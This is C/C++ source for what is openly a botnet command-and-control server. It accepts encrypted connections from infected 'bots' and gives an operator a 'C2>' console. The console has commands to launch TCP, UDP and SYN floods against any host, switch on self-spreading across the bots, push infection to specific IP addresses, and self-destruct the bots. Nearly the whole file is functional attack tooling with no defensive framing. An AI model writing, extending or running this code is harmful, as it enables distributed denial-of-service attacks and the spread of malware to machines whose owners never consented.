#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <signal.h>
#include <errno.h>
#include <time.h>
#include <pthread.h>
#include <vector>
#include <string>
#include <algorithm>
#include <sys/socket.h>
#include <sys/select.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include "crypto.h"

struct bot {
	int fd;
	struct sockaddr_in addr;
	struct crypto_session sess;
};

static std::vector<bot> g_bots;
static pthread_mutex_t g_lock = PTHREAD_MUTEX_INITIALIZER;
static volatile int g_running = 1;

static const uint8_t g_server_seed[32] = {
	0x12,0x34,0x56,0x78,0x9a,0xbc,0xde,0xf0,
	0x0f,0xed,0xcb,0xa9,0x87,0x65,0x43,0x21,
	0x01,0x23,0x45,0x67,0x89,0xab,0xcd,0xef,
	0xff,0xee,0xdd,0xcc,0xbb,0xaa,0x99,0x88
};

static int send_frame(bot *b, const void *data, int len) {
	uint8_t plain[1024];
	uint8_t cipher[1024 + 16];
	if (len > 1008) len = 1008;

	uint16_t nlen = htons((uint16_t)len);
	memcpy(plain, &nlen, 2);
	memcpy(plain + 2, data, len);

	uint8_t tag[16];
	crypto_aead_seal(cipher, tag, plain, len + 2, 0, 0, &b->sess);

	if (write(b->fd, cipher, len + 2) != len + 2) return -1;
	if (write(b->fd, tag, 16) != 16) return -1;
	return 0;
}

static int recv_frame(bot *b, uint8_t *out, int *outlen) {
	uint8_t hdr[2];
	int r = read(b->fd, hdr, 2);
	if (r <= 0) return -1;

	uint16_t plen = ntohs(*(uint16_t *)hdr);
	if (plen < 2 || plen > 1008) return -1;

	uint8_t cipher[1024];
	uint8_t tag[16];
	r = read(b->fd, cipher, plen);
	if (r != plen) return -1;
	r = read(b->fd, tag, 16);
	if (r != 16) return -1;

	uint8_t plain[1024];
	if (crypto_aead_open(plain, cipher, plen, tag, 0, 0, &b->sess) != 0)
		return -1;

	memcpy(out, plain + 2, plen - 2);
	*outlen = plen - 2;
	return 0;
}

static void broadcast_cmd(const char *cmd) {
	pthread_mutex_lock(&g_lock);
	for (size_t i = 0; i < g_bots.size(); i++) {
		bot &b = g_bots[i];
		send_frame(&b, cmd, strlen(cmd));
	}
	pthread_mutex_unlock(&g_lock);
}

static void *bot_handler(void *arg) {
	bot *b = (bot *)arg;
	uint8_t buf[1024];
	int len;
	while (recv_frame(b, buf, &len) == 0) {
		buf[len] = 0;
		printf("[bot %s:%d] %s\n",
		       inet_ntoa(b->addr.sin_addr),
		       ntohs(b->addr.sin_port), (char *)buf);
	}

	pthread_mutex_lock(&g_lock);
	auto it = std::find_if(g_bots.begin(), g_bots.end(),
	                       [b](const bot &x) { return x.fd == b->fd; });
	if (it != g_bots.end()) {
		close(it->fd);
		g_bots.erase(it);
		printf("[!] bot disconnected (%zu remaining)\n", g_bots.size());
	}
	pthread_mutex_unlock(&g_lock);
	delete b;
	return 0;
}

static void *cli_thread(void *arg) {
	(void)arg;
	char line[1024];
	printf("C2> ");
	fflush(stdout);
	while (g_running && fgets(line, sizeof(line), stdin)) {
		size_t len = strlen(line);
		while (len > 0 && (line[len-1] == '\n' || line[len-1] == '\r'))
			line[--len] = 0;
		if (len == 0) {
			printf("C2> ");
			fflush(stdout);
			continue;
		}

		if (strcmp(line, "list") == 0) {
			pthread_mutex_lock(&g_lock);
			printf("%zu bots connected:\n", g_bots.size());
			for (size_t i = 0; i < g_bots.size(); i++) {
				printf("  [%zu] %s:%d\n", i,
				       inet_ntoa(g_bots[i].addr.sin_addr),
				       ntohs(g_bots[i].addr.sin_port));
			}
			pthread_mutex_unlock(&g_lock);
		} else if (strcmp(line, "help") == 0) {
			printf("Commands:\n");
			printf("  list                        list connected bots\n");
			printf("  broadcast <text>            send raw text to all bots\n");
			printf("  attack <m> <h> <p> <d>     send one attack to all bots\n");
			printf("  attackn <n> <m> <h> <p> <d> send attack to N bots only\n");
			printf("  target <h> <p> <d>         broadcast TCP+UDP+SYN flood\n");
			printf("  spreaderon                  enable spreading on all bots\n");
			printf("  spreaderoff                 disable spreading on all bots\n");
			printf("  targetip <ip>               infect specific IP via all bots\n");
			printf("  stop                        stop all attacks\n");
			printf("  killall                     self-destruct all bots + cleanup\n");
			printf("  quit                        exit server\n");
		} else if (strcmp(line, "spreaderon") == 0) {
			broadcast_cmd("spreader on");
			printf("[spreader enabled on %zu bots]\n", g_bots.size());
		} else if (strcmp(line, "spreaderoff") == 0) {
			broadcast_cmd("spreader off");
			printf("[spreader disabled on %zu bots]\n", g_bots.size());
		} else if (strncmp(line, "attackn ", 8) == 0) {
			int n, hlen, plen, dlen;
			char meth[32], h[256], p[16], d[16];
			if (sscanf(line + 8, "%d %31s %255s %15s %15s", &n, meth, h, p, d) == 5 && n > 0) {
				char cmd[512];
				snprintf(cmd, sizeof(cmd), "%s %s %s %s", meth, h, p, d);
				pthread_mutex_lock(&g_lock);
				int sent = 0;
				for (size_t i = 0; i < g_bots.size() && sent < n; i++) {
					send_frame(&g_bots[i], cmd, strlen(cmd));
					sent++;
				}
				pthread_mutex_unlock(&g_lock);
				printf("[sent to %d bots]\n", sent);
			} else {
				printf("usage: attackn <n> <method> <host> <port> <duration>\n");
			}
		} else if (strncmp(line, "attack ", 7) == 0) {
			broadcast_cmd(line + 7);
			printf("[sent to %zu bots]\n", g_bots.size());
		} else if (strncmp(line, "targetip ", 9) == 0) {
			char ip[64];
			if (sscanf(line + 9, "%63s", ip) == 1) {
				char cmd[128];
				snprintf(cmd, sizeof(cmd), "targetip %s", ip);
				broadcast_cmd(cmd);
				printf("[targetip %s sent to %zu bots]\n", ip, g_bots.size());
			}
		} else if (strcmp(line, "killall") == 0) {
			broadcast_cmd("kill 0.0.0.0 0 0");
			printf("[kill sent to %zu bots]\n", g_bots.size());
		} else if (strcmp(line, "quit") == 0 || strcmp(line, "exit") == 0) {
			g_running = 0;
			break;
		} else if (strncmp(line, "broadcast ", 10) == 0) {
			broadcast_cmd(line + 10);
			printf("[sent to %zu bots]\n", g_bots.size());
		} else if (strncmp(line, "target ", 7) == 0) {
			char h[256], p[16], d[16];
			if (sscanf(line + 7, "%255s %15s %15s", h, p, d) == 3) {
				char cmd[512];
				snprintf(cmd, sizeof(cmd), "tcpflood %s %s %s", h, p, d);
				broadcast_cmd(cmd);
				snprintf(cmd, sizeof(cmd), "udpflood %s %s %s", h, p, d);
				broadcast_cmd(cmd);
				snprintf(cmd, sizeof(cmd), "synflood %s %s %s", h, p, d);
				broadcast_cmd(cmd);
				printf("[sent 3 attacks to %zu bots]\n", g_bots.size());
			}
		} else if (strncmp(line, "stop", 4) == 0) {
			broadcast_cmd("stop 0.0.0.0 0 0");
			printf("[stop sent to %zu bots]\n", g_bots.size());
		} else if (strncmp(line, "kill", 4) == 0) {
			broadcast_cmd("kill 0.0.0.0 0 0");
			printf("[kill sent to %zu bots]\n", g_bots.size());
		} else {
			printf("unknown command: %s\n", line);
		}
		printf("C2> ");
		fflush(stdout);
	}
	g_running = 0;
	return 0;
}

int main(int argc, char **argv) {
	int port = 6777;
	if (argc > 1) port = atoi(argv[1]);

	uint8_t server_pk[32], server_sk[32];
	crypto_keypair(server_pk, server_sk, g_server_seed);

	printf("[*] Server public key: ");
	for (int i = 0; i < 32; i++) printf("%02x", server_pk[i]);
	printf("\n");
	printf("[*] Copy this key into client's g_server_pk[] array\n");

	signal(SIGPIPE, SIG_IGN);

	int srv = socket(AF_INET, SOCK_STREAM, 0);
	if (srv < 0) { perror("socket"); return 1; }

	int one = 1;
	setsockopt(srv, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));

	struct sockaddr_in sa = {0};
	sa.sin_family = AF_INET;
	sa.sin_port = htons(port);
	sa.sin_addr.s_addr = INADDR_ANY;

	if (bind(srv, (struct sockaddr *)&sa, sizeof(sa)) < 0) {
		perror("bind"); return 1;
	}
	if (listen(srv, 128) < 0) { perror("listen"); return 1; }

	printf("[*] C2 server listening on 0.0.0.0:%d\n", port);

	pthread_t tid;
	pthread_create(&tid, 0, cli_thread, 0);
	pthread_detach(tid);

	fd_set rfds;
	while (g_running) {
		FD_ZERO(&rfds);
		FD_SET(srv, &rfds);
		int maxfd = srv;

		pthread_mutex_lock(&g_lock);
		for (size_t i = 0; i < g_bots.size(); i++) {
			FD_SET(g_bots[i].fd, &rfds);
			if (g_bots[i].fd > maxfd) maxfd = g_bots[i].fd;
		}
		pthread_mutex_unlock(&g_lock);

		struct timeval tv = {1, 0};
		int r = select(maxfd + 1, &rfds, 0, 0, &tv);
		if (r < 0) {
			if (errno == EINTR) continue;
			break;
		}

		if (FD_ISSET(srv, &rfds)) {
			struct sockaddr_in ca;
			socklen_t cl = sizeof(ca);
			int c = accept(srv, (struct sockaddr *)&ca, &cl);
			if (c >= 0) {
				bot *b = new bot;
				b->fd = c;
				b->addr = ca;

				if (crypto_handshake_server(&b->sess, c, server_sk, server_pk) != 0) {
					close(c);
					delete b;
					printf("[-] handshake failed from %s:%d\n",
					       inet_ntoa(ca.sin_addr), ntohs(ca.sin_port));
					continue;
				}

				pthread_mutex_lock(&g_lock);
				g_bots.push_back(*b);
				pthread_mutex_unlock(&g_lock);

				pthread_t bt;
				pthread_create(&bt, 0, bot_handler, b);
				pthread_detach(bt);

				printf("[+] bot authenticated from %s:%d (%zu total)\n",
				       inet_ntoa(ca.sin_addr),
				       ntohs(ca.sin_port), g_bots.size());
			}
		}
	}

	close(srv);
	printf("[*] server stopped\n");
	return 0;
}
